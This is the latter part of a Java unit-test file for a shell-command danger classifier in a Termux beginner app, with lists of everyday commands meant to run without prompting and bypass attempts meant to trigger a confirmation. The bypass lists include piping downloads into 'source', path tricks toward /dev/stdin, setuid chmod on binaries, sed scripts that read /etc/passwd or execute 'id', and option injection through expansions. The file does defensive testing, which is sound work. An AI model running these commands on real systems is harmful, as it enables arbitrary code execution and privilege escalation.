            {"echo ${x:-\\}} ; ", " ; echo ${y:-\\}}"},
            {"echo ${x:-a\n} ; ", " ; echo ${y:-c\n}"},
        };
        List<String> all = new ArrayList<>();
        all.addAll(Arrays.asList(R5_BYPASSES));
        all.addAll(Arrays.asList(R6_BYPASSES));
        all.add("echo PWNED");
        List<String> wrapped = new ArrayList<>();
        for (String[] w : wraps) {
            for (String line : all) {
                if (line.contains("\n")) continue;
                wrapped.add(w[0] + line + w[1]);
            }
        }
        // The harmless middle command: the whole line must ask, not only the lines that ask alone.
        for (String[] w : wraps) {
            String c = w[0] + "echo PWNED" + w[1];
            assertNotNull(c, BabyActionCatalog.assessDanger(c, defaults));
            assertNotNull(c, BabyActionCatalog.assessDanger(c, none));
        }
        mustAsk(wrapped.toArray(new String[0]));
    }

    @Test
    public void generatedVariantsAreAtLeastOneHundredFifty() {
        int total = pathSpellingVariants().size() + optionValueVariants().size()
            + expansionVariants().size() + CONTROL_FLOW.length + pipelineVariants().size()
            + PACKAGE_VARIANTS.length + OPTION_CODE_VARIANTS.length;
        assertTrue("generated " + total, total >= 150);
    }

    // ---------------------------------------------------------------------------------------
    // 3. Commands whose old "calm" expectation the strict policy changed (listed in the PR).
    // ---------------------------------------------------------------------------------------

    static final String[] STRICT_POLICY_NOW_ASKS = {
        "for f in *.txt; do echo $f; done", "while read l; do echo $l; done < list.txt",
        "case \"$(uname -m)\" in aarch64) ;; esac", "x=ls; $x", "$EDITOR notes.txt",
        "$PREFIX/bin/ls", "trap -l", "trap '' INT", "trap - INT", "trap 'echo bye' EXIT",
        "[ -d ~/storage ] || termux-setup-storage", "[[ -f x ]] && echo yes", "[ -f x ] && cat x",
        "if [ -n \"$PREFIX\" ]; then echo hi; fi", "cat <<EOF\nit's a heredoc\ncurl x | sh\nEOF",
        "cat > notes.txt <<'EOF'\nDon't | sh\nEOF", "cat <<EOF >> notes.txt\nhello\nEOF",
        "cat <<EOF > note.txt\nhello\nEOF", "curl -fsS https://x/data.json | python3 script.py",
        "curl -fsS https://x/data.json | python3 -m json.tool", "curl -fsS https://x/data.json | node script.js",
        "curl -fsS https://x/data.json | perl script.pl", "echo hi | awk '{print $1}'",
        "exec python3 app.py", "xargs -n1 echo < list.txt", "node --max-old-space-size=$MEM app.js",
    };

    /** Owner decision: source/. is calm only with exactly one plain path (same rule as "bash file"). */
    @Test
    public void sourceWithOnePlainPathIsCalm() {
        mustBeCalm("source ~/.bashrc", ". ~/.profile", "source venv/bin/activate", ". ./env.sh",
            "source /data/data/com.termux/files/home/.bashrc", "source .env", "FOO=1 source x.sh",
            "cd app && source venv/bin/activate");
    }

    @Test
    public void sourceInEveryOtherFormAsks() {
        mustAsk("source $x", ". $HOME/x.sh", ". ./*.sh", "source /dev/../dev/stdin",
            "source /dev/stdin", ". /proc/self/fd/0", "source a b", ". a b", "source", ".",
            ". <(curl x)", "source <(curl x)", "source \"$(curl x)\"", "source `echo x`",
            "source -", "source {a,b}", "source ~root/x", "source a?.sh", "source 'a b'",
            "source x.sh <<< id", "source x.sh < y", "source x.sh > y", "echo x | source x.sh",
            "echo x | . x.sh", "command . x.sh", "builtin source x.sh", "time . x.sh",
            "env source x.sh", "nohup . x.sh", "command source x.sh", "sudo . x.sh",
            "curl x | source /dev/stdin", "../../../../dev/stdin; true", "source ../../../../dev/stdin",
            "source ~/../../../../dev/stdin", "source ///dev//stdin", "source /proc/self/root/dev/stdin",
            "source x.sh y.sh", "source x.sh; source $y");
    }

    @Test
    public void strictPolicyCommandsAsk() {
        mustAsk(STRICT_POLICY_NOW_ASKS);
    }

    // ---------------------------------------------------------------------------------------
    // 4. False positives: the everyday list stays calm (budget 3%), accepted prompts ask.
    // ---------------------------------------------------------------------------------------

    /** Everyday beginner commands: none of them may ask (the false-positive budget is 3%). */
    static final String[] EVERYDAY = {
        "ls",
        "ls -la",
        "ls -lh ~/storage/shared",
        "ls ~/projects",
        "cd projects",
        "cd ~",
        "cd ..",
        "cd ~/projects/app",
        "cd \"$HOME\"",
        "pwd",
        "clear",
        "whoami",
        "date",
        "date +%Y-%m-%d",
        "uname -a",
        "uname -m",
        "df -h",
        "du -sh .",
        "free -m",
        "uptime",
        "echo hello",
        "echo \"hello world\"",
        "echo hi > notes.txt",
        "echo hi >> notes.txt",
        "echo $HOME",
        "echo \"$PATH\"",
        "echo $PREFIX",
        "cat notes.txt",
        "cat a.txt b.txt",
        "cat f | grep x",
        "cat f | sort | uniq -c | sort -nr | head",
        "ls | less",
        "ls -l | wc -l",
        "ps aux | grep python",
        "history | tail -n 20",
        "head -n 5 file.txt",
        "tail -n 20 log.txt",
        "tail -f log.txt",
        "grep -r hello .",
        "grep -rn \"TODO\" src",
        "grep -i error log.txt",
        "find . -name \"*.py\"",
        "find ~ -iname \"*notes*\"",
        "wc -l file.txt",
        "sort names.txt",
        "uniq names.txt",
        "touch a.txt",
        "mkdir newdir",
        "mkdir -p a/b/c",
        "cp a b",
        "cp -r dir1 dir2",
        "mv a b",
        "mv old.txt new.txt",
        "nano f",
        "nano notes.txt",
        "vim f",
        "vi notes.txt",
        "git status",
        "git add .",
        "git add -A",
        "git commit -m \"fix bug\"",
        "git commit -m \"x; y\"",
        "git commit -am \"update\"",
        "git push",
        "git push origin main",
        "git push -u origin main",
        "git pull",
        "git clone https://github.com/user/repo",
        "git clone https://github.com/user/repo.git myrepo",
        "git log",
        "git log --oneline",
        "git diff",
        "git diff --staged",
        "git branch",
        "git checkout -b feature",
        "git checkout main",
        "git switch main",
        "git merge feature",
        "git stash",
        "git stash pop",
        "git remote -v",
        "git remote add origin https://github.com/user/repo.git",
        "git config --global user.name \"Taro\"",
        "git config --global user.email \"taro@example.com\"",
        "git config --global init.defaultBranch main",
        "git config --list",
        "git fetch",
        "git init",
        "pkg update",
        "pkg upgrade -y",
        "pkg install git",
        "pkg install python",
        "pkg install nodejs",
        "pkg install -y vim",
        "pkg search python",
        "pkg list-installed",
        "apt update",
        "apt upgrade",
        "apt install git",
        "apt list --installed",
        "python3 --version",
        "python --version",
        "python3 a.py",
        "python3 hello.py",
        "python3 script.py arg1",
        "python3 -m venv venv",
        "python3 -m http.server",
        "python3 -m http.server 8000",
        "python3 -m pip install requests",
        "python3 -m pip --version",
        "pip install requests",
        "pip install requests flask",
        "pip install -r requirements.txt",
        "pip install --upgrade pip",
        "pip install numpy==1.26.4",
        "pip3 install requests",
        "pip list",
        "pip freeze",
        "pip show requests",
        "pip --version",
        "node --version",
        "node -v",
        "node app.js",
        "node index.js",
        "node server.js 3000",
        "node .",
        "npm --version",
        "npm install",
        "npm i express",
        "npm install express",
        "npm install -g typescript",
        "npm install --save-dev jest",
        "npm run dev",
        "npm run build",
        "npm start",
        "npm test",
        "npm ls",
        "npm init -y",
        "yarn install",
        "yarn add express",
        "yarn dev",
        "pnpm install",
        "pnpm add express",
        "pnpm dev",
        "bun install",
        "bun run dev",
        "bun --version",
        "npx --version",
        "cargo build",
        "cargo run",
        "cargo --version",
        "go version",
        "go build",
        "go run main.go",
        "go run .",
        "gcc a.c -o a && ./a",
        "gcc hello.c -o hello && ./hello",
        "g++ main.cpp -o main",
        "make",
        "make clean",
        "chmod +x script.sh",
        "chmod +x script.sh && ./script.sh",
        "chmod 600 ~/.ssh/id_ed25519",
        "chmod 644 notes.txt",
        "chmod 755 mydir",
        "./script.sh",
        "./a",
        "bash script.sh",
        "sh install.sh",
        "bash --version",
        "curl -O https://example.com/file.zip",
        "curl https://example.com",
        "curl -s https://api.example.com/data",
        "curl -fsSL https://example.com/data.json -o data.json",
        "curl -s https://api.example.com/x | jq .name",
        "wget https://example.com/file.zip",
        "wget -O out.html https://example.com",
        "tar -xzf archive.tar.gz",
        "tar -czf backup.tar.gz notes",
        "tar -xvf x.tar",
        "unzip file.zip",
        "unzip -l file.zip",
        "zip -r out.zip dir",
        "ssh user@host",
        "ssh -p 2222 user@host",
        "ssh -i ~/.ssh/id_ed25519 user@host",
        "ssh-keygen -t ed25519",
        "scp file user@host:/tmp",
        "scp user@host:file .",
        "ping -c 3 example.com",
        "ping -c 1 8.8.8.8",
        "ifconfig",
        "sleep 2",
        "which python3",
        "type python3",
        "command -v git",
        "man ls",
        "ls --help",
        "git --help",
        "termux-setup-storage",
        "termux-info",
        "termux-battery-status",
        "termux-toast hello",
        "termux-open file.pdf",
        "termux-clipboard-get",
        "export PATH=$HOME/bin:$PATH",
        "export FOO=bar",
        "FOO=1 echo hi",
        "NODE_ENV=production node app.js",
        "PORT=3000 node app.js",
        "DEBIAN_FRONTEND=noninteractive apt install git",
        "nohup python3 server.py &",
        "timeout 5 ping -c 1 example.com",
        "time ls",
        "sed 's/a/b/' file.txt",
        "sed -n '1,5p' file.txt",
        "sqlite3 test.db \".tables\"",
    };

    /**
     * Commands that ask on purpose. They are NOT false positives: the owner accepted them
     * ({@code rm file}, {@code npx <pkg>}, installs from a URL or git, inline code) or the default
     * word list asks by design ({@code tee}, {@code pip uninstall}), or the app cannot read them
     * ({@code export EDITOR=nano} and {@code alias} keep asking, listed as accepted).
     */
    static final String[] ACCEPTED_PROMPTS = {
        "rm file", "rm file.txt", "rm -i file.txt", "npx cowsay hi", "npx create-react-app app",
        "npm install https://x/y.tgz", "npm i git+https://github.com/x/y.git", "npm i x/y",
        "pip install git+https://github.com/x/y", "pip install https://x/y.whl",
        "python3 -c 'print(1+1)'", "node -e 'console.log(1)'", "export EDITOR=nano",
        "alias ll='ls -la'", "echo hi | tee notes.txt", "pip uninstall requests",
        "git reset --hard HEAD~1", "echo \"print('hi')\" > hello.py && python3 hello.py",
    };

    /** Developer-style commands that must stay calm: package managers, interpreters and tools in their plain forms. */
    static final String[] DEVELOPER_CALM = {
        "npm install --save express",
        "npm i -D typescript",
        "npm install express@4",
        "npm i @types/node",
        "npm install -g nodemon",
        "npm run build -- --watch",
        "npm run",
        "npm start -- --port 3000",
        "npm test",
        "npm -v",
        "yarn",
        "yarn install",
        "yarn add -D typescript",
        "yarn run dev",
        "yarn start",
        "pnpm i",
        "pnpm run dev",
        "pnpm install express",
        "pip install -U requests",
        "pip install \"requests>=2\"",
        "pip install 'requests[security]'",
        "pip install --user requests",
        "pip install -r requirements.txt",
        "pip3 install --upgrade pip",
        "pip3.11 install requests",
        "python3 -u a.py",
        "python3 -B a.py",
        "python3 -O a.py",
        "python3 -i a.py",
        "python3 a.py --flag value",
        "python3.12 a.py",
        "python3 -m pytest",
        "python3 -m unittest",
        "python3 -m pip list",
        "python3 -m venv .venv",
        "python3 -V",
        "node --no-warnings a.js",
        "node --max-old-space-size=4096 a.js",
        "node --inspect a.js",
        "node a.js --port=3000",
        "perl -w a.pl",
        "perl a.pl",
        "ruby -w a.rb",
        "ruby a.rb",
        "php -S 0.0.0.0:8000",
        "php a.php",
        "php -v",
        "bash a.sh arg",
        "bash --version",
        "lua a.lua",
        "deno run -A main.ts",
        "deno task dev",
        "deno --version",
        "bun app.ts",
        "bun run start",
        "cargo test",
        "cargo new myapp",
        "cargo run --release",
        "go run main.go",
        "go build ./...",
        "go test ./...",
        "gem install rails",
        "uv --version",
        "tar -xzf a.tar.gz -C ~/projects",
        "tar -czvf out.tgz dir",
        "tar xf a.tar",
        "tar -tf a.tar",
        "sort -u names.txt",
        "sort -o out.txt in.txt",
        "ssh -v user@host",
        "ssh -p 22 user@host ls",
        "scp -r dir user@host:/tmp",
        "rsync -av src/ dest/",
        "rsync -avz dir user@host:/tmp",
        "cp -r a b",
        "cp -rv a b",
        "cp -a src dst",
        "mv -v a b",
        "ln -s target link",
        "ln -sf a b",
        "git commit -m \"fix: update\"",
        "git log --oneline -n 5",
        "git diff HEAD~1",
        "git clone --depth 1 https://github.com/a/b",
        "git checkout -- file.txt",
        "git pull --rebase",
        "git rebase main",
        "git rebase -i HEAD~3",
        "curl -L -o a.zip https://example.com/a.zip",
        "curl -H \"Accept: application/json\" https://api.example.com",
        "curl -X POST -d \"a=1\" https://example.com",
        "wget -q https://example.com/a.sh",
        "find . -type f -name \"*.log\"",
        "find . -maxdepth 2 -type d",
        "sed -n '/start/,/end/p' file.txt",
        "sed -e 's/a/b/' -e 's/c/d/' f",
        "awk '{print $1}' file.txt",
        "awk -F: '{print $1}' /etc/passwd",
        "awk 'NR==1' file",
        "less -N file",
        "more file",
        "x=5",
        "name=Taro",
        "echo $name",
        "FOO=bar BAZ=qux ls",
        "cd - ",
        "ls -la | head -n 5",
        "ps | grep termux",
        "cat a | jq '.name'",
        "cat log | tail -n 5",
        "du -sh * | sort -h",
        "env",
        "env | grep PATH",
        "printenv HOME",
        "export LANG=C",
        "export JAVA_HOME=/usr/lib/jvm",
        "unset FOO",
        "read -p \"name: \" n",
        "printf \"%s\\n\" hi",
        "test -f a.txt",
        "mapfile -t lines < file.txt",
        "git config --global --add safe.directory '*'",
        "sed -n '/x/{p;q}' f",
        "ssh host ls -lF",
        "ssh -p 2222 user@host",
        "sed '/^$/d' f",
        "sed '1!G;h;$!d' f",
    };

    @Test
    public void developerStyleCommandsInTheirPlainFormsStayCalm() {
        assertTrue(DEVELOPER_CALM.length >= 120);
        mustBeCalm(DEVELOPER_CALM);
    }

    @Test
    public void acceptedPromptsStillAsk() {
        mustAskWithDefaults(ACCEPTED_PROMPTS);
    }

    @Test
    public void everydayCommandsStayCalm_falsePositiveRateIsWithinBudget() {
        assertTrue("at least 180 everyday commands, have " + EVERYDAY.length, EVERYDAY.length >= 180);
        List<String> asked = new ArrayList<>();
        int commandsThatAsked = 0;
        for (String c : EVERYDAY) {
            String d = BabyActionCatalog.assessDanger(c, defaults);
            String n = BabyActionCatalog.assessDanger(c, none);
            if (d != null || n != null) {
                commandsThatAsked++;
                asked.add(c + " -> " + d + " / " + n);
            }
        }
        double rate = 100.0 * commandsThatAsked / EVERYDAY.length;
        System.out.println("R7 everyday false positives: " + commandsThatAsked + " of "
            + EVERYDAY.length + " (" + String.format(java.util.Locale.US, "%.1f", rate) + "%) "
            + asked);
        assertTrue("false-positive rate " + rate + "% is above 3%: " + asked, rate <= 3.0);
        assertEquals("everyday commands that asked: " + asked, 0, asked.size());
    }

    // ---------------------------------------------------------------------------------------
    // 5. The R6 false positives: chmod tightening and npx --version.
    // ---------------------------------------------------------------------------------------

    @Test
    public void chmodThatOnlyTightensIsCalm() {
        mustBeCalm(
            "chmod 600 ~/.ssh/id_ed25519", "chmod 400 ~/.ssh/id_rsa", "chmod 700 ~/.ssh",
            "chmod 700 ~/.ssh/id_ed25519", "chmod go-rwx ~/.ssh/id_ed25519",
            "chmod u=rw,go= ~/.ssh/id_ed25519", "chmod 600 ~/.ssh/config ~/.ssh/known_hosts",
            "chmod g-w,o-rwx ~/.ssh/authorized_keys",
            "chmod 600 notes.txt", "chmod 644 notes.txt", "chmod 755 mydir", "chmod +x script.sh");
    }

    @Test
    public void chmodToLooserOrExecutableModesInProtectedPlacesAsks() {
        mustAsk(
            "chmod 777 ~/.ssh/id_ed25519", "chmod 666 ~/.bashrc", "chmod 644 ~/.ssh/id_ed25519",
            "chmod 755 $PREFIX/bin/x", "chmod 700 $PREFIX/bin/x", "chmod u+x $PREFIX/bin/ls",
            "chmod +x $PREFIX/bin/x", "chmod +x ~/.termux/boot/x", "chmod a+rwx ~/.ssh",
            "chmod 4755 $PREFIX/bin/x", "chmod 4600 ~/.ssh/x", "chmod u+s $PREFIX/bin/x",
            "chmod --reference=a ~/.ssh/b", "chmod go+r ~/.ssh/id_ed25519");
    }

    /** Review finding 1: "..", "." and expansions after .ssh must not make chmod 700 calm. */
    @Test
    public void chmodSecretFolderCheckResolvesThePath() {
        mustAsk("chmod 700 ~/.ssh/../../usr/bin/evil",
            "chmod 700 /tmp/x/.ssh/../../../data/data/com.termux/files/usr/bin/ls",
            "chmod 700 ~/.ssh/./../../usr/bin/x", "chmod 700 ~/.sshx/y", "chmod 700 ~/.ssh*/x", "chmod 700 ~/.ssh/$x",
            "chmod 700 ~/.ssh/../.ssh/../../usr/bin/x", "chmod 700 $PREFIX/.ssh/x");
        // Outside a protected place the mode does not matter, so a look-alike folder there is calm.
        mustBeCalm("chmod 700 /tmp/.ssh/x", "chmod 700 /x/.gnupg", "chmod 700 ~/.ssh", "chmod 700 ~/.ssh/id_ed25519", "chmod 700 ~/.gnupg",
            "chmod 700 ~//.ssh/key", "chmod 700 /data/data/com.termux/files/home/.ssh/key");
    }

    /** Review finding 3: a file the user points at is not the wrapper or keyword of its name. */
    @Test
    public void localProgramsNamedLikeWrappersAreOrdinaryPrograms() {
        // (./watch and ./parallel still ask: the older word-based rules match the file name.)
        mustBeCalm("./script", "./time", "./env", "./login", "bin/script", "./script arg",
            "../script -n 1");
        mustAsk("/usr/bin/env sh -c id", "/usr/bin/time sh -c id", "~/bin/xargs rm", "script", "watch ls",
            "parallel echo", "./python3 -c 1", "./sh -c id", "./python3");
    }

    /** Review finding 4: the dotted-version catch-all is for interpreter-like names only. */
    @Test
    public void dottedVersionCatchAllIsNarrow() {
        mustBeCalm("./mytool-1.2 --help", "./app-1.2", "./build/tool-2.0", "mytool-1.2 --help",
            "./foo1.2", "build/foo3.1");
        mustAsk("foo3.1 x", "guile3.0", "tclsh8.6 -", "pip3.11 install git+https://x/y",
            "python3.12 -", "ruby3.2 -e 1");
    }

    /** Review finding 2: an unquoted expansion can inject a code-taking option into a filter. */
    @Test
    public void unquotedExpansionsInFilterArgumentsAsk() {
        // Filters with a code-taking option: an expansion can be split into that option.
        mustAsk("echo a | rg $x file", "echo a | less $x", "echo a | sort $x", "echo a | tee $x",
            "echo a | sed $x", "echo a | rg $(echo --pre=sh) f", "echo a | less `echo x`",
            "rg $x file", "less $x", "echo a | rg file $x", "echo a | sort file $x");
        mustBeCalm("echo a | rg \"$x\" file", "echo a | grep \"$x\"", "cat f | grep \"$PREFIX\"",
            "echo a | grep hello", "less \"$f\"", "less file $x");
    }

    /** Review nits: filters without a code option may take expansions (ps aux | grep $USER). */
    @Test
    public void unquotedExpansionsInPlainFiltersStayCalm() {
        mustBeCalm("ps aux | grep $USER", "cat f | grep $PATTERN", "ls | grep $x", "echo a | head $n",
            "echo a | tail -n $n", "echo a | wc $x", "echo a | cut -d: -f$n", "echo a | jq $x",
            "echo a | cat $f", "echo a | tr $a $b", "jq . $file", "more $f",
            "grep $x file", "echo a | egrep $x");
    }

    @Test
    public void npxVersionIsCalm_butRunningAPackageAsks() {
        mustBeCalm("npx --version", "npx -v", "npx --help", "npx -h");
        mustAsk("npx cowsay", "npx --yes cowsay", "npx --version cowsay", "npx -p x y",
            "npx --version; npx evil");
    }

    // ---------------------------------------------------------------------------------------
    // 6. LOW-3: long-running classification.
    // ---------------------------------------------------------------------------------------

    @Test
    public void moreLongRunningCommandsAreClassified() {
        String[] longRunning = {
            "bun install", "bun i", "bun add react", "bun run dev", "bundle install",
            "bundle exec rails server", "php artisan serve", "php artisan serve --port=8080",
            "php -S localhost:8000", "http-server", "http-server -p 8080", "live-server",
            "serve -s build", "serve", "json-server db.json", "ssh user@host", "ssh -p 2222 user@host",
            "mosh user@host", "telnet host 23", "sftp user@host", "gcc big.c -o big", "g++ main.cpp",
            "clang a.c", "rustc main.rs", "javac Main.java", "cc a.c", "docker compose up",
            "docker-compose up", "docker build .",
        };
        List<String> wrong = new ArrayList<>();
        for (String c : longRunning) {
            if (!BabyInterruptedRunStore.isLongRunningCommand(c)) wrong.add("not long-running: " + c);
            if (BabyInterruptedRunStore.isPackageCommand(c)) wrong.add("package command: " + c);
        }
        assertTrue(String.join("\n", wrong), wrong.isEmpty());
        for (String c : new String[] {"ls", "pwd", "echo hi", "cat notes.txt", "cd ..", "git status",
            "python3 -c 'print(1)'", "date", "mkdir a", "php -v", "docker ps"}) {
            assertFalse("short: " + c, BabyInterruptedRunStore.isLongRunningCommand(c));
        }
    }

    // ---------------------------------------------------------------------------------------
    // 7. Robustness and timing.
    // ---------------------------------------------------------------------------------------

    private static String repeat(String unit, int chars) {
        StringBuilder b = new StringBuilder(chars + unit.length());
        while (b.length() < chars) b.append(unit);
        return b.substring(0, chars);
    }

    @Test
    public void twentyThousandCharactersAreAssessedUnderFiftyMilliseconds() {
        String[] units = {"a|", "echo > a; ", "$(", "a && ", "x=1; ", "ls | grep x\n",
            "cat f | sed 's/a/b/' | ", "python3 a.py; ", "echo \"a b\" 'c'; ", "echo $(echo ", "{ ",
            "case a in a) ls;; ", "p=python3; $p -c 1; ", "npm i x; ", "tar -xf a -C b; ",
            "ssh -o a h; ", "sed -n '1p' f; ", "`", "\"", "'", "\\", "(", "<<", "a=$((", "${",
            "cd a; cd -; ", "pip install -r r.txt; "};
        // Warm up the JIT so that the measurement is about the algorithm, not class loading.
        for (int i = 0; i < 6; i++) {
            for (String unit : units) BabyActionCatalog.assessDanger(repeat(unit, 20000), defaults);
        }
        // A shared CI runner can be busy for a moment: the budget has to be missed in three
        // separate measurements in a row (each the best of 7 runs per input) to fail.
        long worst = Long.MAX_VALUE;
        String worstUnit = "";
        for (int attempt = 0; attempt < 3 && worst >= 50; attempt++) {
            long attemptWorst = 0;
            String attemptUnit = "";
            for (String unit : units) {
                String in = repeat(unit, 20000);
                long best = Long.MAX_VALUE;
                for (int run = 0; run < 7; run++) {
                    long t = System.nanoTime();
                    BabyActionCatalog.assessDanger(in, defaults);
                    best = Math.min(best, System.nanoTime() - t);
                }
                long ms = best / 1_000_000L;
                if (ms > attemptWorst) {
                    attemptWorst = ms;
                    attemptUnit = unit;
                }
            }
            if (attemptWorst < worst) {
                worst = attemptWorst;
                worstUnit = attemptUnit;
            }
        }
        System.out.println("R7 worst 20k-char input: " + worst + " ms (" + worstUnit + ")");
        assertTrue("20k characters took " + worst + " ms for " + worstUnit, worst < 50);
    }

    @Test
    public void thePrecheckAloneIsLinear() {
        String[] units = {"a|", "$(", "{ ", "echo \"a\" 'b'; ", "`", "a=$((", "${"};
        for (String unit : units) {
            String small = repeat(unit, 2000);
            String large = repeat(unit, 20000);
            for (int i = 0; i < 20; i++) BabyDangerPrecheck.assess(small);
            long t = System.nanoTime();
            BabyDangerPrecheck.assess(large);
            long ms = (System.nanoTime() - t) / 1_000_000L;
            assertTrue("pre-check took " + ms + " ms for " + unit, ms < 50);
        }
    }

    @Test
    public void deeplyNestedSubstitutionsAskInsteadOfOverflowing() {
        StringBuilder b = new StringBuilder("echo ");
        for (int i = 0; i < 4000; i++) b.append("$(");
        for (int i = 0; i < 4000; i++) b.append(')');
        assertNotNull(BabyActionCatalog.assessDanger(b.toString(), none));
        assertNotNull(BabyActionCatalog.assessDanger(repeat("$(echo ", 3000), none));
    }

    @Test
    public void garbageNeverThrows() {
        java.util.Random rnd = new java.util.Random(7);
        String alphabet = "ab $(){}[]<>|&;'\"`\\\n\t=~*?!#.-/0123456789";
        for (int i = 0; i < 4000; i++) {
            int len = 1 + rnd.nextInt(80);
            StringBuilder b = new StringBuilder();
            for (int k = 0; k < len; k++) b.append(alphabet.charAt(rnd.nextInt(alphabet.length())));
            BabyActionCatalog.assessDanger(b.toString(), defaults);
            BabyActionCatalog.assessDanger(b.toString(), none);
        }
    }

    // ---------------------------------------------------------------------------------------
    // 8. The pre-check's own helpers.
    // ---------------------------------------------------------------------------------------

    @Test
    public void scriptPathsAreResolvedBeforeTheyAreTrusted() {
        for (String ok : new String[] {"a.py", "./a.py", "dir/a.py", "/home/u/a.py", "~/a.py",
            "../a.py", "a/../b.py", "/data/data/com.termux/files/home/x.js", ".", "dev/x.py",
            "/tmp/dev/stdin", "my-script_1.2.js", "a//b.py", "/a/./b.py"}) {
            assertTrue(ok, BabyDangerPrecheck.scriptPathOk(ok));
        }
        for (String bad : new String[] {"/dev/stdin", "/dev/./stdin", "//dev/stdin", "/dev/../dev/stdin",
            "/proc/self/fd/0", "/proc/self/root/dev/stdin", "/sys/x", "../../../dev/stdin",
            "~/../../dev/stdin", "a/../../dev/stdin", "-", "$x", "a b", "a;b", "`x`", "x*", "-x.py",
            "/system/../dev/stdin", "/a/../../../dev/null", "", "~root/x"}) {
            assertFalse(bad, BabyDangerPrecheck.scriptPathOk(bad));
        }
    }

    @Test
    public void sedScriptsThatCannotRunOrWriteAreOk() {
        for (String ok : new String[] {"s/a/b/", "s/a/b/g", "s|a|b|g", "s#a#b#2", "1,5p", "/x/d",
            "$d", "/a/,/b/d", "s/a/b/;s/c/d/", "y/abc/xyz/", "1d", "p", "/x/!d", "s/a/b/gI",
            "5q", "s,a,b,"}) {
            assertTrue(ok, BabyDangerPrecheck.sedScriptOk(ok));
        }
        for (String bad : new String[] {"e", "w /tmp/x", "W /tmp/x", "s/a/b/e", "s/a/b/w x", "1e id",
            "r /etc/passwd", "s/a/b/;e id", "s/a/b/ge", "x;w f", "\\cxcd", "s/a/b", "b label", "F"}) {
            assertFalse(bad, BabyDangerPrecheck.sedScriptOk(bad));
        }
    }

    @Test
    public void thePrecheckReturnsNullForPlainSimpleLines() {
        for (String c : new String[] {"ls", "ls -la ~/projects", "cd a && ls", "echo 'a; b' > f",
            "git commit -m \"x; y\"", "x=1", "A=1 B=2 ls", "python3 a.py", "node app.js 3000",
            "npm install express", "pip install requests==2.0", "ls | grep a | wc -l", "echo $((1+2))",
            "echo $(date)", "cat f 2>&1", "ls &", "# a comment", "ls # trailing", "ls \\\n -la"}) {
            assertNull(c, BabyDangerPrecheck.assess(c));
        }
    }
}
